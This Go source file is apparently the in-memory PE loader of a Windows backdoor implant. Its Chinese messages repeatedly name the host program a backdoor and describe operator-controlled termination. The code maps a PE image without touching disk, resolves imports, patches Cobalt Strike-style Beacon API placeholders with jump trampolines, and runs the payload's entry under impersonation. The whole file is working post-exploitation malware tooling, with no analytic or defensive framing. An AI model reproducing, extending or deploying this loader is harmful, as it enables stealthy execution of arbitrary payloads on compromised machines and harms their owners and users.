//go:build windows

package bof

import (
	"encoding/binary"
	"fmt"
	"runtime"
	"strings"
	"syscall"
	"unsafe"

	"golang.org/x/text/encoding/simplifiedchinese"
)

// RunPE loads a x64 PE32+ image (bof-pe): maps sections, resolves imports,
// applies base relocations, overwrites Beacon API export placeholders with
// jumps to the loader implementations and invokes the entry export. It never
// writes the image to disk. Execution governance (single session, no time
// limit, operator termination via 0xAB, output caps) mirrors bof.Run.
func RunPE(object []byte, args []byte, entry string) (string, error) {
	if runtime.GOARCH != "amd64" {
		return "", fmt.Errorf("仅支持 Windows x64 后门加载 PE 插件")
	}
	if entry == "" {
		entry = "go"
	}
	out := &Output{}

	f, err := ParsePE(object)
	if err != nil {
		return "", fmt.Errorf("PE 加载失败：解析：%w", err)
	}
	entryRVA, ok := f.ExportFuncs[entry]
	if !ok {
		return "", fmt.Errorf("PE 加载失败：入口：导出表不含 %q", entry)
	}

	base, err := allocImage(uintptr(f.SizeOfImage))
	if err != nil {
		return "", fmt.Errorf("PE 加载失败：分配：%w", err)
	}
	for _, s := range f.Sections {
		raw := f.SectionRaw(s)
		if len(raw) == 0 {
			continue
		}
		dst := unsafe.Slice((*byte)(unsafe.Pointer(base+uintptr(s.VirtualAddress))), len(raw))
		copy(dst, raw)
	}

	ensureBeaconAPI()

	// Beacon API 注入之一：导出占位覆写。beacon_compatibility 形态的 PE
	// 把 Beacon* 占位函数编译进映像并导出，内部代码直接调用占位本体——
	// 只改导出地址表拦不住这些调用，必须把占位函数体改成跳转蹦床。
	// 覆写发生在节属性收紧之前（此刻整块映像仍可写）。
	for name, rva := range f.ExportFuncs {
		impl, ok := beaconAPI[name]
		if !ok || !patchExportJump(f, base, rva, impl) {
			continue
		}
	}

	// Beacon API 注入之二：影子导入 DLL。按 beacon_compatibility.lib 链接
	// 的 PE 在导入表里引用 beacon_compatibility.dll，直接解析到加载器实现。
	imps, err := f.Imports()
	if err != nil {
		return "", fmt.Errorf("PE 加载失败：导入：%w", err)
	}
	for _, imp := range imps {
		phantom := isBeaconCompatDLL(imp.DLL)
		for _, fn := range imp.Functions {
			var addr uintptr
			switch {
			case phantom && fn.IsOrdinal:
				return "", fmt.Errorf("PE 加载失败：导入：beacon_compatibility 不支持按序数导入")
			case phantom:
				addr = apiAddr(fn.Name)
				if addr == 0 {
					return "", fmt.Errorf("PE 加载失败：导入：beacon_compatibility 未提供 %s", fn.Name)
				}
			case fn.IsOrdinal:
				a, err := resolveOrdinal(imp.DLL, fn.Ordinal)
				if err != nil {
					return "", fmt.Errorf("PE 加载失败：导入：%w", err)
				}
				addr = a
			default:
				a, err := resolveDLL(withDLLSuffix(imp.DLL), fn.Name)
				if err != nil {
					return "", fmt.Errorf("PE 加载失败：导入：%w", err)
				}
				addr = a
			}
			var buf [8]byte
			binary.LittleEndian.PutUint64(buf[:], uint64(addr))
			copy(unsafe.Slice((*byte)(unsafe.Pointer(base+uintptr(fn.IATRVA))), 8), buf[:])
		}
	}

	if err := applyPERelocs(f, base); err != nil {
		return "", fmt.Errorf("PE 加载失败：重定位：%w", err)
	}
	protectPESections(f, base)
	flushCode(base, uintptr(f.SizeOfImage))

	// 会话占用在加载完成后才建立（与 bof.Run 同一时序）。
	sess, err := beginSession(out)
	if err != nil {
		return "", err
	}
	defer endSession(sess)

	entryAddr := base + uintptr(entryRVA)
	var argsPtr uintptr
	if len(args) > 0 {
		p, err := allocNative(len(args), pageReadWrite)
		if err != nil {
			return "", fmt.Errorf("PE 加载失败：参数分配：%w", err)
		}
		copy(unsafe.Slice((*byte)(unsafe.Pointer(p)), len(args)), args)
		argsPtr = p
	}

	handleCh := make(chan uintptr, 1)
	entryDone := make(chan struct{})
	go func() {
		defer close(entryDone)
		runtime.LockOSThread()
		defer runtime.UnlockOSThread()
		if revert := applyImpersonation(); revert != nil {
			defer revert()
		}
		if h := duplicateCurrentThread(); h != 0 {
			handleCh <- h
		}
		setTLS(sess)
		defer setTLS(nil)
		syscall.SyscallN(entryAddr, argsPtr, uintptr(len(args)))
	}()

	// 入口不限时，终止时机由操作员经 0xAB kill 决定（与 bof.Run 同一语义）。
	select {
	case <-entryDone:
		select {
		case h := <-handleCh:
			procCloseHandle.Call(h)
		default:
		}
	case <-sess.kill:
		sess.expire()
		terminated := false
		select {
		case h := <-handleCh:
			terminated = terminateEntryThread(h)
		default:
		}
		if terminated {
			out.Add(CallbackError, []byte("PE 执行被操作员强制终止，已终止执行线程；若该线程持有系统锁，后门可能不稳定，必要时重启后门"))
		} else {
			out.Add(CallbackError, []byte("PE 执行被操作员强制终止，已放弃等待；该 PE 后续输出不再回传"))
		}
	}

	// 异步回调同样不限时：回调全部注销或操作员终止为止。
	if !sess.isExpired() {
		sess.setPhase("async")
		if sess.waitKill() {
			out.Add(CallbackError, []byte("PE 异步回调被操作员强制终止，后续输出不再回传"))
			sess.expire()
		}
	}

	text := out.Render(GBKConvert(func(b []byte) ([]byte, error) {
		return simplifiedchinese.GBK.NewDecoder().Bytes(b)
	}))
	if text == "" {
		text = "PE 执行完成（无输出）"
	}
	return text, nil
}

// patchExportJump stomps an exported placeholder with `mov rax, imm64; jmp
// rax` (12 bytes) redirecting every caller to the loader implementation.
func patchExportJump(f *PEFile, base uintptr, rva uint32, impl uintptr) bool {
	if impl == 0 || rva == 0 {
		return false
	}
	// 蹦床必须完整落在同一节的虚拟范围内。
	for _, s := range f.Sections {
		size := s.VirtualSize
		if s.SizeOfRawData > size {
			size = s.SizeOfRawData
		}
		if rva >= s.VirtualAddress && rva+12 <= s.VirtualAddress+size {
			code := make([]byte, 0, 12)
			code = append(code, 0x48, 0xB8)
			var b [8]byte
			binary.LittleEndian.PutUint64(b[:], uint64(impl))
			code = append(code, b[:]...)
			code = append(code, 0xFF, 0xE0)
			copy(unsafe.Slice((*byte)(unsafe.Pointer(base+uintptr(rva))), 12), code)
			return true
		}
	}
	return false
}

// isBeaconCompatDLL 判定影子导入 DLL：按 beacon_compatibility.lib 链接的
// PE 在导入表里引用这个名字，解析时直接映射到加载器的 Beacon API。
func isBeaconCompatDLL(dll string) bool {
	name := strings.ToLower(strings.TrimSpace(dll))
	name = strings.TrimSuffix(name, ".dll")
	return name == "beacon_compatibility"
}

// withDLLSuffix 补齐 .dll 后缀（大小写不敏感判断）。
func withDLLSuffix(dll string) string {
	if strings.HasSuffix(strings.ToLower(dll), ".dll") {
		return dll
	}
	return dll + ".dll"
}

// resolveOrdinal 按序数解析导出（GetProcAddress 的序数形态）。
func resolveOrdinal(dll string, ord uint32) (uintptr, error) {
	h := loadDLL(withDLLSuffix(dll))
	if h == 0 {
		return 0, fmt.Errorf("LoadLibrary %s 失败", dll)
	}
	addr, _, _ := procGetProcAddress.Call(h, uintptr(ord))
	if addr == 0 {
		return 0, fmt.Errorf("%s 导出序数 %d 不存在", dll, ord)
	}
	return addr, nil
}

// applyPERelocs applies base relocations. x64 images only emit DIR64
// (ABSOLUTE entries are padding and already skipped by the parser); anything
// else fails loudly instead of writing a half-relocated image.
func applyPERelocs(f *PEFile, base uintptr) error {
	blocks, err := f.RelocBlocks()
	if err != nil {
		return err
	}
	delta := int64(base) - int64(f.ImageBase)
	for _, b := range blocks {
		for _, e := range b.Entries {
			target := base + uintptr(b.PageRVA) + uintptr(e.Offset)
			switch e.Type {
			case PERelocHigh64:
				v := int64(binary.LittleEndian.Uint64(unsafe.Slice((*byte)(unsafe.Pointer(target)), 8)))
				var buf [8]byte
				binary.LittleEndian.PutUint64(buf[:], uint64(v+delta))
				copy(unsafe.Slice((*byte)(unsafe.Pointer(target)), 8), buf[:])
			default:
				return fmt.Errorf("不支持的重定位类型 %d（x64 映像只应出现 DIR64）", e.Type)
			}
		}
	}
	return nil
}

// protectPESections 收紧节属性为最小权限。
func protectPESections(f *PEFile, base uintptr) {
	for _, s := range f.Sections {
		size := s.VirtualSize
		if size == 0 {
			size = s.SizeOfRawData
		}
		if size == 0 {
			continue
		}
		ex := s.Characteristics&0x20000000 != 0 // IMAGE_SCN_MEM_EXECUTE
		wr := s.Characteristics&0x80000000 != 0 // IMAGE_SCN_MEM_WRITE
		prot := uintptr(pageReadOnly)
		switch {
		case ex && wr:
			prot = pageExecuteReadWrite
		case ex:
			prot = pageExecuteRead
		case wr:
			prot = pageReadWrite
		}
		var old uint32
		procVirtualProtect.Call(base+uintptr(s.VirtualAddress), uintptr(size), prot, uintptr(unsafe.Pointer(&old)))
	}
}
